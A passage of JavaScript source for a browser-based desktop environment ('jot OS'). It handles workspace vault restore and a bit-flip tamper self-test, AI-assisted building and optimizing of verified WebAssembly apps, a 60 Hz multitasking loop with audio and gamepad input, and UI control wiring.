    if (Array.isArray(obj.ytHistory)) ytHistory = obj.ytHistory;
    if (Array.isArray(obj.ytSaved)) ytSaved = obj.ytSaved;
    if (obj.vfs && typeof obj.vfs === 'object') vfs = { ...defaultVfs(), ...obj.vfs };
    if (Array.isArray(obj.savedApps)) for (const a of obj.savedApps) registerAppInLibrary({ ...a, builtin: false });
    if (obj.brain && window.jotAiBridge && window.jotAiBridge.importBrainVault) window.jotAiBridge.importBrainVault(obj.brain);
    if (obj.opt && window.jotOpt && window.jotOpt.importVaultState) window.jotOpt.importVaultState(obj.opt);
    if (Array.isArray(obj.slots)) {
      const pos = [{ x: 24, y: 20 }, { x: 386, y: 20 }, { x: 748, y: 20 }, { x: 200, y: 80 }];
      for (const s of obj.slots) {
        if (s.idx < 0 || s.idx > 3) continue;
        slots[s.idx].prio = s.prio; slots[s.idx].budgetUs = s.budgetUs || 4000;
        if (s.appId && s.state > 0) { await launchAppInSlot(s.idx, s.appId, pos[s.idx]); if (s.state === 2) togglePauseSlot(s.idx); }
        else closeSlot(s.idx);
      }
    }
    if (Array.isArray(obj.ipcRoutes)) for (const r of obj.ipcRoutes) { if (r.active) grantIpcRoute(r.ep, r.src, r.dst); else revokeIpcRoute(r.ep); }
    if (typeof obj.focusedSlot === 'number') focusSlot(obj.focusedSlot);
    lastVaultInfo = { verified: true, sha256: rec.sha256, savedAt: obj.savedAt || Date.now(), apps: Array.isArray(obj.savedApps) ? obj.savedApps.length : 0, elites: (obj.brain && obj.brain.elites ? obj.brain.elites.length : 0) + (obj.opt && obj.opt.archive ? obj.opt.archive.length : 0) };
    if (!quiet) notify('🔒 Restored SHA-256 verified workspace', 'ok');
    renderFilesWindow(); renderMonitorWindow();
    return { ok: true, sha256: rec.sha256, restoredApps: lastVaultInfo.apps, elites: lastVaultInfo.elites };
  }

  async function tamperVaultAudit() {
    if (!dk) return { rejected: false };
    let rec = await storageGetVault();
    if (!rec) { await saveVault(true); rec = await storageGetVault(); }
    const bytes = enc.encode(rec.payload).slice();
    bytes[Math.floor(bytes.length / 2)] ^= 1;
    dk.writeSha256Hex(rec.sha256);
    const n = dk.writeVaultPayload(bytes);
    const before = dk.num(DW.vaultBad);
    const ok = dk.call(DCMD.VAULT_VERIFY, n, 0, 0);
    const after = dk.num(DW.vaultBad);
    const rejected = ok === 0n && after > before;
    notify(rejected ? '🛡 SECURITY PASS: 1-bit tampered Vault REJECTED!' : 'Tamper check failed', rejected ? 'ok' : 'bad');
    renderMonitorWindow();
    return { rejected, vaultBad: after };
  }

  async function createAppWithAi(promptText, targetSlot = -1, onStepCb = null, signal = undefined) {
    const bridge = window.jotAiBridge;
    const cfg = getActiveAiConfig();
    if (signal) cfg.signal = signal;
    if (!bridge || !cfg.model) return { ok: false, reason: 'Select an available AI in AI Hub (✦) first' };
    const dst = (targetSlot >= 0 && targetSlot <= 3) ? targetSlot : ((slots.find(s => s.state === 0) || slots[3]).idx);
    notify('✦ AI (' + formatAiLabel(cfg) + ') building verified app…', 'active');
    const evalCandidate = async src => {
      const built = await askFn('build', { source: src }, 60000);
      if (!built.verify.ok) return { ok: false, gate: 1, reason: built.verify.reason, diagnostics: built.diagnostics };
      if (!built.compile.ok || !built.wasm) return { ok: false, gate: 2, reason: built.compile.reason, diagnostics: built.diagnostics };
      const adm = await askFn('admit', { bytes: built.wasm, wcet: 0 }, 60000);
      if (!adm.cert || !adm.cert.ok) return { ok: false, gate: 3, reason: adm.cert ? adm.cert.reason : 'cert failed', diagnostics: adm.cert ? adm.cert.diagnostics : [] };
      if (!adm.abi || !adm.abi.ok || !adm.module) return { ok: false, gate: 4, reason: adm.abi ? adm.abi.reason : 'ABI failed', diagnostics: [] };
      return { ok: true, gate: 0, reason: '', diagnostics: [], module: adm.module, cert: adm.cert.json, telemetry: adm.telemetry, source: src };
    };
    const res = await bridge.runAiRepairLoop({
      config: cfg, maxRounds: 5,
      prompt: 'Target Practical App ABI v2 (256x256 + Keyboard + Audio) using lib/gfx2d.jots and lib/ui.jots. Keep the unit compact (~100-220 lines) and syntactically valid on Round 1. User request: ' + promptText,
      wcetBudget: 80000000, evaluate: evalCandidate,
      onStep: st => {
        notify('✦ AI Round ' + st.round + ': ' + st.status, st.status === 'VERIFIED' ? 'ok' : 'active');
        if (onStepCb) onStepCb(st);
      },
    });
    if (res.ok && res.source) {
      const unit = (/^@unit\s+(\S+)/m.exec(res.source) || ['', 'ai_app'])[1];
      const mounted = await loadSourceIntoSlot(dst, res.source, { id: 'ai:' + unit, label: unit, icon: '✦', unit, builtin: false }, false);
      if (mounted.ok) { await saveVault(true); notify('✦ Installed "' + unit + '"!', 'ok'); return { ok: true, slot: dst, unit, rounds: res.rounds }; }
    }
    notify('AI app rejected: ' + (res.reason || 'failed'), 'bad');
    return { ok: false, rounds: res.rounds || 0, reason: res.reason || 'failed' };
  }

  async function optimizeSlotWithAi(slotIdx, customConfig = null) {
    const slot = slots[slotIdx], bridge = window.jotAiBridge;
    const cfg = customConfig || getActiveAiConfig();
    if (!slot || !slot.source || !bridge || !cfg.model) return { ok: false, reason: 'No active AI or empty slot' };
    notify('⚡ Optimizing ' + slot.label + ' via ' + cfg.model + '…', 'active');
    const optPrompt = [
      'Optimize this live jot OS app for lower latency and WCET while preserving exact ABI v' + slot.abiVer + ' signature and behavior.',
      'Current exec: ' + slot.execUs + ' us. Keep @cap.grant(none) and req proof.zero_alloc(). Output ONLY the complete .jots unit.',
      '```jots', slot.source.trim(), '```',
    ].join('\n');
    const evalCandidate = async src => {
      const built = await askFn('build', { source: src }, 60000);
      if (!built.verify.ok) return { ok: false, gate: 1, reason: built.verify.reason, diagnostics: built.diagnostics };
      if (!built.compile.ok || !built.wasm) return { ok: false, gate: 2, reason: built.compile.reason, diagnostics: built.diagnostics };
      const adm = await askFn('admit', { bytes: built.wasm, wcet: 0 }, 60000);
      if (!adm.cert || !adm.cert.ok) return { ok: false, gate: 3, reason: adm.cert ? adm.cert.reason : 'cert failed', diagnostics: adm.cert ? adm.cert.diagnostics : [] };
      if (!adm.abi || !adm.abi.ok || !adm.module) return { ok: false, gate: 4, reason: adm.abi ? adm.abi.reason : 'ABI failed', diagnostics: [] };
      return { ok: true, gate: 0, reason: '', diagnostics: [], module: adm.module, cert: adm.cert.json, telemetry: adm.telemetry, source: src };
    };
    const res = await bridge.runAiRepairLoop({
      config: cfg, maxRounds: 5, prompt: optPrompt, wcetBudget: Math.max(20000000, slot.wcet || 80000000),
      evaluate: evalCandidate, onStep: st => notify('⚡ Optimizing R' + st.round + ': ' + st.status, st.status === 'VERIFIED' ? 'ok' : 'active'),
    });
    if (res.ok && res.source) {
      const nextUnit = (/^@unit\s+(\S+)/m.exec(res.source) || ['', slot.unit])[1];
      const mounted = await loadSourceIntoSlot(slotIdx, res.source, { id: 'opt:' + nextUnit, label: slot.label, icon: slot.icon, unit: nextUnit, builtin: false, bgAudio: slot.bgAudio }, true);
      if (mounted.ok) { dk.call(DCMD.ESC_CLEAR, slotIdx, 0, 0); await saveVault(true); notify('⚡ Upgraded ' + nextUnit + ' seamlessly', 'ok'); renderMonitorWindow(); return { ok: true, slot: slotIdx, rounds: res.rounds, wcet: mounted.wcet, certDigest: mounted.certDigest }; }
    }
    notify('Optimization rejected (app untouched)', 'bad');
    return { ok: false, slot: slotIdx, rounds: res.rounds || 0, reason: res.reason || 'failed' };
  }

  // ---- 60 Hz Multitasking Loop + Background Audio + Live Resource Telemetry ------------------------------------
  const frameAudioBuffers = [];
  let lastPadConnected = null;
  let cachedPadPill = null;
  let cachedVolPop = null;

  function deskFrame(now) {
    if (!deskActive || !initialized || !dk) { rafId = 0; return; }
    if (document.hidden) { lastFrameMs = 0; rafId = requestAnimationFrame(deskFrame); return; }
    const dt = lastFrameMs > 0 ? (now - lastFrameMs) : 16.6;
    if (lastFrameMs > 0 && dt > 34) deskDropped++;
    lastFrameMs = now;
    deskFrames++;
    if (now - deskFpsSince >= 1000) {
      deskFps = Math.round(deskFrames * 1000 / Math.max(1, now - deskFpsSince));
      deskFrames = 0; deskFpsSince = now;
    }

    const sApi = sys();
    let execPacked = 0n, ipcHint = 0n;
    frameAudioBuffers.length = 0;
    const audioMuted = !sApi || (sApi.isAudioMuted ? sApi.isAudioMuted() : sApi.getAudioState().muted);
    const audioPeak = sApi ? (sApi.getAudioPeak ? sApi.getAudioPeak() : sApi.getAudioState().peak) : 0;
    const padState = sApi ? sApi.pollGamepads() : { connected: false, keysMask: 0n, stickX: 128, stickY: 128 };
    if (padState.connected !== lastPadConnected) {
      lastPadConnected = padState.connected;
      if (!cachedPadPill) cachedPadPill = $('os-bar-pad');
      if (cachedPadPill) cachedPadPill.hidden = !padState.connected;
    }

    for (let i = 0; i < 4; i++) {
      const s = slots[i];
      if (s.state !== 1 || !s.fn) continue;
      if (dk.word(DW.slotBase + i * DW.slotStride + 11) > 0n) s.paramA = dk.word(DW.slotBase + i * DW.slotStride + 10) & 255n;
      const win = windows.get('wasm-' + i);
      if (win && win.minimized && !s.bgAudio) continue;
      const isFocusedWasm = win && focusedWinId === win.id && !win.minimized;
      const keys = isFocusedWasm ? (keysMask | padState.keysMask) : 0n;
      const pA = isFocusedWasm && padState.connected ? BigInt(padState.stickX) : s.paramA;
      const pB = isFocusedWasm && padState.connected ? BigInt(padState.stickY) : s.paramB;
      const t0 = performance.now();
      let ret = 0n;
      try {
        s.tick += 1n;
        if (s.abiVer >= 2) {
          const ptr = (BigInt(s.mouse.down ? 1 : 0) << 32n) | (BigInt(s.mouse.y & 1023) << 16n) | BigInt(s.mouse.x & 1023);
          ret = BigInt.asUintN(64, s.fn(s.fbPtr, s.stPtr, s.auPtr, s.tick, ptr, keys, pA, pB));
          if (!audioMuted && s.auI32 && (isFocusedWasm || s.bgAudio)) frameAudioBuffers.push(s.auI32);
        } else {
          ret = BigInt.asUintN(64, s.fn(s.tick, BigInt(s.mouse.x & 127), BigInt(s.mouse.y & 127), BigInt(s.mouse.down ? 1 : 0), s.paramA, s.paramB, s.stPtr, s.fbPtr));
        }
      } catch { s.state = 2; }
      const us = Math.max(1, Math.min(65535, Math.round((performance.now() - t0) * 1000)));
      s.execUs = us; s.lastRet = ret;
      execPacked |= BigInt(us) << BigInt(i * 16);

      // Studio SFX layer synchronized to verified Wasm game state transitions
      if (!audioMuted && isFocusedWasm && s.stU64 && sApi && sApi.playStudioSfx) {
        const magic = Number(s.stU64[0]);
        if (magic === 41602) {
          const sc = Number(s.stU64[5]), dm = Number(s.stU64[7]);
          let activeLasers = 0;
          for (let l = 0; l < 6; l++) if (Number(s.stU64[128 + l * 4]) !== 0) activeLasers++;
          if (activeLasers > s.sfxPrev.lasers) sApi.playStudioSfx('laser', 72, 0.72);
          if (sc > s.sfxPrev.score) sApi.playStudioSfx('explode', 48, 0.85);
          if (dm > s.sfxPrev.dmg) sApi.playStudioSfx('hit', 42, 0.82);
          s.sfxPrev.lasers = activeLasers; s.sfxPrev.score = sc; s.sfxPrev.dmg = dm;
        } else if (magic === 41401) {
          const sc = Number(s.stU64[6]), lv = Number(s.stU64[7]), sfx = Number(s.stU64[9]), note = Number(s.stU64[10]);
          if (sc > s.sfxPrev.score) sApi.playStudioSfx('brick', note || 72, 0.78);
          else if (sfx > s.sfxPrev.sfx && note === 64) sApi.playStudioSfx('paddle', 64, 0.65);
          if (lv < s.sfxPrev.lives) sApi.playStudioSfx('hit', 45, 0.75);
          s.sfxPrev.score = sc; s.sfxPrev.lives = lv; s.sfxPrev.sfx = sfx;
        }
      }

      if (!win || !win.minimized) {
        if (s.gpuEnabled && s.gpuRenderer) {
          const modeLbl = s.gpuRenderer.render(s, now, audioPeak);
          if (modeLbl) s.gpuModeLabel = modeLbl;
        } else if (s.ctx && s.img && s.fbU8) {
          if (!s.zeroCopyImg) s.img.data.set(s.fbU8);
          s.ctx.putImageData(s.img, 0, 0);
        }
      }

      for (let ri = 0; ri < ipcRoutes.length; ri++) {
        const r = ipcRoutes[ri];
        if (r.active && r.src === i) {
          ipcHint = 1n;
          const payload = (ret !== 0n ? ret : (s.tick * 7n + BigInt(s.mouse.x))) & 0xFFFFFFFFn;
          if ((s.tick % 15n) === 0n || ret !== r.lastVal) {
            if (dk.call(DCMD.IPC_SEND, r.ep, i, payload) === 1n) { r.lastVal = payload; r.count = dk.num(DW.ipcBase + r.ep * DW.ipcStride + 7); }
          }
        }
      }
    }

    if (sApi && (frameAudioBuffers.length > 0 || audioPeak > 0)) sApi.playMixedPcm(frameAudioBuffers);
    dk.call(DCMD.TICK, execPacked, 16667n, ipcHint);

    if ((dk.num(DW.ticks) & 7) === 0) {
      resHistory.push({ frameMs: dt, totalUs: dk.num(DW.totalExecUs), fps: deskFps, pmm: dk.num(DW.pmmInUse), audioPeak });
      if (resHistory.length > 90) resHistory.shift();
      for (let i = 0; i < 4; i++) {
        const s = slots[i];
        if (s.state > 0) {
          const meta = s._metaEl || (s._metaEl = $('desk-win-meta-' + i));
          if (meta) {
            const mode = (s.gpuEnabled && s.gpuRenderer) ? s.gpuModeLabel : 'CPU';
            meta.textContent = (s.state === 2 ? 'PAUSED · ' : '') + deskFps + ' FPS · ' + s.execUs + ' us · ' + mode;
          }
        }
      }
      if (!cachedVolPop) cachedVolPop = $('os-vol-pop');
      if ((cachedVolPop && !cachedVolPop.hidden) || !audioMuted) renderVolumeUi();
      renderMonitorWindow();
    }
    rafId = requestAnimationFrame(deskFrame);
  }

  function feedSystem1() {
    if (!dk || !deskActive) return;
    const tel = {
      ready_pct: dk.num(DW.telemetry + 0), starve_cnt: dk.num(DW.telemetry + 1),
      same_pct: dk.num(DW.telemetry + 2), rej_pct: dk.num(DW.telemetry + 3),
      hit_pct: dk.num(DW.telemetry + 4), regime: dk.num(DW.telemetry + 5),
      total_exec_us: dk.num(DW.telemetry + 6), active_slots: dk.num(DW.telemetry + 7),
    };
    const pill = $('os-bar-sys1');
    let extra = '';
    if (window.jotOpt && window.jotOpt.feedLiveWorkload) {
      const rep = window.jotOpt.feedLiveWorkload(tel);
      if (rep && rep.speedup) extra = ' · ' + (rep.speedup / 100).toFixed(2) + 'x';
    }
    if (pill) {
      const txt = (REGIME_NAMES[tel.regime] || 'Balanced') + extra;
      if (pill.dataset.lastKey !== txt) {
        pill.dataset.lastKey = txt;
        pill.innerHTML = icUi('activity', 12) + '<span>' + txt + '</span>';
      }
    }
  }

  function updateClock() {
    const el = $('os-bar-clock');
    const clk = formatLiveClockParts();
    if (el && el.textContent !== clk.barStr) {
      el.textContent = clk.barStr;
      el.title = clk.fullDate + ' · ' + clk.tzShort + ' — ' + tr('navDatetime');
    }
    const lt = $('set-live-time'), ld = $('set-live-date'), ltz = $('set-live-tz');
    if (lt && lt.textContent !== clk.timeStr) lt.textContent = clk.timeStr;
    if (ld && ld.textContent !== clk.fullDate) ld.textContent = clk.fullDate;
    if (ltz && ltz.textContent !== clk.tzShort) ltz.textContent = clk.tzShort;
  }

  function mapKeyBit(code) {
    switch (code) {
      case 'ArrowLeft': case 'KeyA': return 0n;
      case 'ArrowRight': case 'KeyD': return 1n;
      case 'ArrowUp': case 'KeyW': return 2n;
      case 'ArrowDown': case 'KeyS': return 3n;
      case 'Space': return 4n;
      case 'Enter': return 5n;
      case 'KeyZ': return 6n;
      case 'KeyX': return 7n;
      case 'Backspace': return 18n;
      case 'Escape': return 19n;
      default:
        if (code && code.startsWith('Digit') && code.length === 6) return BigInt(8 + (code.charCodeAt(5) - 48));
        return -1n;
    }
  }

  function wireGlobalControls() {
    window.addEventListener('keydown', ev => {
      if (!deskActive) return;
      if ((ev.ctrlKey || ev.metaKey) && ev.key.toLowerCase() === 'k') { ev.preventDefault(); toggleSpotlight(); return; }
      if (ev.key === 'Escape') { hideContextMenu(); toggleSpotlight(false); const vp = $('os-vol-pop'); if (vp) vp.hidden = true; return; }
      const tag = ev.target && ev.target.tagName;
      if (tag === 'INPUT' || tag === 'TEXTAREA' || tag === 'SELECT') return;
      const bit = mapKeyBit(ev.code);
      if (bit >= 0n) { keysMask |= (1n << bit); ev.preventDefault(); }
    });
    window.addEventListener('keyup', ev => { const bit = mapKeyBit(ev.code); if (bit >= 0n) keysMask &= ~(1n << bit); });

    document.addEventListener('click', ev => {
      hideContextMenu();
      const m = $('os-menu-pop'); if (m) m.hidden = true;
      const vp = $('os-vol-pop'); if (vp) vp.hidden = true;
      if (Date.now() - lastMarqueeEndAt < 180) return;
      if (!ev.target || !ev.target.closest('.desk-icon')) {
        deskSelectedPaths.clear();
        document.querySelectorAll('.desk-icon.sel').forEach(n => n.classList.remove('sel'));
      }
    });

    // Right-click on desktop wallpaper + Rubber-band Marquee Multi-Selection + Drag-and-Drop files from real Local PC!
    const stage = $('os-stage');
    if (stage) {
      attachMarqueeSelection(stage, {
        itemSelector: '.desk-icon[data-path]',
        canStart: ev => !ev.target.closest('.jot-win, .desk-icon'),
        getSelected: () => deskSelectedPaths,
        onUpdate: hit => {
          deskSelectedPaths.clear();
          for (const p of hit) deskSelectedPaths.add(p);
          stage.querySelectorAll('.desk-icon[data-path]').forEach(n => n.classList.toggle('sel', deskSelectedPaths.has(n.dataset.path)));
        },
        onFinish: () => {
          if (deskSelectedPaths.size > 1) notify(deskSelectedPaths.size + ' desktop items selected', '');
        },
      });
      stage.oncontextmenu = ev => {
        if (ev.target.closest('.jot-win')) return;
        ev.preventDefault();
        showContextMenu(ev.clientX, ev.clientY, desktopContextItems());
      };
      stage.ondragover = ev => { ev.preventDefault(); stage.classList.add('drop-active'); };
      stage.ondragleave = () => stage.classList.remove('drop-active');
      stage.ondrop = async ev => {
        ev.preventDefault(); stage.classList.remove('drop-active');
        const files = Array.from(ev.dataTransfer && ev.dataTransfer.files || []);
        if (!files.length) return;
        let count = 0;
        for (const f of files) {
          if (f.size > 65536) continue;
          vfsWrite(normPath(f.name, '/home/Desktop'), await f.text());
          count++;
        }
        if (count) { await saveVault(true); notify('Dropped ' + count + ' file(s) onto Desktop (/home/Desktop)', 'ok'); }
      };
    }

    // Bottom Strip controls
    if ($('os-menu-btn')) {
      $('os-menu-btn').onclick = e => { e.stopPropagation(); const m = $('os-menu-pop'); if (m) m.hidden = !m.hidden; };
    }
    if ($('rail-brand')) $('rail-brand').onclick = () => toggleSpotlight(true);
    if ($('rail-settings-btn')) $('rail-settings-btn').onclick = () => openApp('settings');
    if ($('os-bar-settings')) $('os-bar-settings').onclick = () => openApp('settings');
    if ($('os-menu-settings')) $('os-menu-settings').onclick = () => openApp('settings');
    if ($('os-menu-monitor')) $('os-menu-monitor').onclick = () => openApp('monitor');
    if ($('os-menu-devices')) $('os-menu-devices').onclick = () => openApp('devices');
    if ($('os-menu-grid')) $('os-menu-grid').onclick = () => arrangeWindows('grid');
    if ($('os-menu-save')) $('os-menu-save').onclick = () => saveVault(false);
    const isLocalHost = typeof location !== 'undefined' && /^(localhost|127\.0\.0\.1|\[::1\])$/i.test(location.hostname);
    if ($('os-menu-shutdown')) {
      $('os-menu-shutdown').hidden = !isLocalHost;
      if ($('os-menu-shutdown-sep')) $('os-menu-shutdown-sep').hidden = !isLocalHost;
      $('os-menu-shutdown').onclick = () => { const b = $('shutdown'); if (b) b.click(); };
    }
    if ($('os-bar-clock')) $('os-bar-clock').onclick = () => openApp('settings', { tab: 'datetime' });

    if ($('os-bar-spot')) $('os-bar-spot').onclick = () => toggleSpotlight(true);
    if ($('os-bar-sound')) {
      $('os-bar-sound').onclick = async e => {
        e.stopPropagation();
        const vp = $('os-vol-pop');
        if (vp) vp.hidden = !vp.hidden;
        if (sys() && sys().listAudioOutputs) await sys().listAudioOutputs();
        renderVolumeUi();
      };
    }
    if ($('os-vol-pop')) $('os-vol-pop').onclick = e => e.stopPropagation();
    if ($('vol-range')) $('vol-range').oninput = e => { if (sys()) { sys().setVolume(e.target.value); renderVolumeUi(); } };
    if ($('vol-mute-btn')) $('vol-mute-btn').onclick = () => { if (sys()) { sys().setMuted(!sys().getAudioState().muted); renderVolumeUi(); } };
    if ($('vol-sink')) {
      $('vol-sink').onchange = async e => {
        if (!sys()) return;
        const r = await sys().setAudioOutput(e.target.value);
        notify(r.ok ? '🎧 Audio output switched' : ('Audio output: ' + r.reason), r.ok ? 'ok' : '');
        renderDevicesWindow();
      };
    }
    if ($('os-bar-pad')) $('os-bar-pad').onclick = () => openApp('devices');
    if (sys() && sys().onGamepadChange) {
      sys().onGamepadChange(({ connected, id }) => {
        notify(connected ? ('🎮 Gamepad connected: ' + id.slice(0, 40)) : '🎮 Gamepad disconnected', connected ? 'ok' : '');
        renderDevicesWindow();
      });
    }

    if ($('os-bar-sys1')) $('os-bar-sys1').onclick = () => openApp('monitor');
    if ($('os-bar-dev')) $('os-bar-dev').onclick = () => openApp('devices');
    if ($('os-bar-vault')) $('os-bar-vault').onclick = () => saveVault(false);
    if ($('os-bar-ai')) $('os-bar-ai').onclick = () => openApp('ai');
    if ($('os-spot-in')) $('os-spot-in').oninput = e => renderSpotlight(e.target.value);
    if ($('os-spotlight')) $('os-spotlight').onclick = e => { if (e.target.id === 'os-spotlight') toggleSpotlight(false); };
  }

  async function initDesk(deskModule, ask) {
    if (initialized) { setActive(true); return; }
    askFn = ask;
    attachDeskKernel(await WebAssembly.instantiate(deskModule, { env: { __jot_cap_gate: () => 0n } }));
    dk.call(DCMD.BOOT);
    applyOsSettings(false);
    wireGlobalControls();
    renderRail();
    renderVolumeUi();
    updateClock();
    if (!clockTimer) clockTimer = setInterval(updateClock, 1000);

    // Probe existing AIs & hardware interfaces in background on boot!
    refreshAiDiscovery().catch(() => {});
    refreshDevices().catch(() => {});

    const restored = await restoreVault(true);
    if (!restored.ok) {
      openNotesWindow('/home/Documents/Welcome.txt');
      const nw = windows.get('notes');
      if (nw) { nw.x = 36; nw.y = 28; nw.w = 600; nw.h = 370; nw.el.style.left = nw.x + 'px'; nw.el.style.top = nw.y + 'px'; nw.el.style.width = nw.w + 'px'; nw.el.style.height = nw.h + 'px'; }
      notify('jot OS ready — Pick any app on the left rail · Right-click anywhere for menu', 'ok');
    } else {
      notify('Welcome back — SHA-256 verified workspace restored', 'ok');
    }

    initialized = true;
    deskFpsSince = performance.now();
    renderStatusBarPills();
    renderMonitorWindow();
    setActive(true);
    if (!sys1Timer) sys1Timer = setInterval(feedSystem1, 2000);
  }

  function setActive(on) {
    deskActive = !!on;
    if (typeof document !== 'undefined') document.body.classList.toggle('os-desktop-mode', deskActive);
    if (deskActive && initialized && !rafId) {
      lastFrameMs = 0; deskFpsSince = performance.now();
      rafId = requestAnimationFrame(deskFrame);
    }
  }

  window.jotDesk = {
    init: initDesk, setActive, openApp, closeWindow, arrangeWindows, snapWindow, setTheme,
    getSettings: () => ({ ...osSettings }),
    applySettings: (patch, persist = true) => { if (patch && typeof patch === 'object') Object.assign(osSettings, patch); applyOsSettings(persist); return { ...osSettings }; },
    installPackage, uninstallPackage, switchAiHubTab,
    launchAppInSlot, closeSlot, focusSlot, grantIpcRoute, revokeIpcRoute, testForgedIpc,
    saveVault, restoreVault, tamperVaultAudit, createAppWithAi, optimizeSlotWithAi, registerAppInLibrary,
    refreshAiDiscovery, refreshDevices, showContextMenu, desktopContextItems,
    setAudioEnabled: on => { if (sys()) { sys().setMuted(!on); renderVolumeUi(); } },
    setVolume: v => { if (sys()) { const r = sys().setVolume(v); renderVolumeUi(); return r; } return null; },
    vfsList, vfsRead, vfsWrite, vfsDelete, vfsMkdir, runTerminalCommand,
    getOpenWindows: () => Array.from(windows.values()).map(w => ({ id: w.id, appId: w.appId, kind: w.kind, title: w.title, minimized: w.minimized, x: w.x, y: w.y, w: w.w, h: w.h })),
    triggerSlowSlotForTest: (slotIdx = 1) => {
      if (!dk) return null;
      const hi = BigInt(6000) << BigInt(slotIdx * 16);
      for (let i = 0; i < 5; i++) dk.call(DCMD.TICK, hi, 16667n, 0n);
      renderMonitorWindow();
      return { escActive: dk.num(DW.escActive), escSlot: dk.num(DW.escSlot) };
    },
    snapshot: () => dk ? {
      digest: dk.word(DW.digest).toString(16).padStart(16, '0'),
      theme: currentTheme,
      activeSlots: dk.num(DW.activeSlots), ticks: dk.num(DW.ticks), switches: dk.num(DW.switches),
      ipcDelivered: dk.num(DW.ipcDelivered), ipcRefused: dk.num(DW.ipcRefused), pmmInUse: dk.num(DW.pmmInUse),
      escActive: dk.num(DW.escActive), escSlot: dk.num(DW.escSlot), sys2Swaps: dk.num(DW.sys2Swaps),
      vaultSeals: dk.num(DW.vaultSeals), vaultOk: dk.num(DW.vaultOk), vaultBad: dk.num(DW.vaultBad),
      vault: lastVaultInfo, dropped: deskDropped, vfsCount: Object.keys(vfs).length, openWindows: windows.size,
      audio: sys() ? sys().getAudioState() : null,
      aiDiscovered: lastAiScan.discovered.length,
      hwReady: !!lastHwProbe,
      slots: slots.map(s => ({ idx: s.idx, state: s.state, unit: s.unit, abiVer: s.abiVer, execUs: s.execUs, tick: Number(s.tick) })),
    } : null,
  };
})();
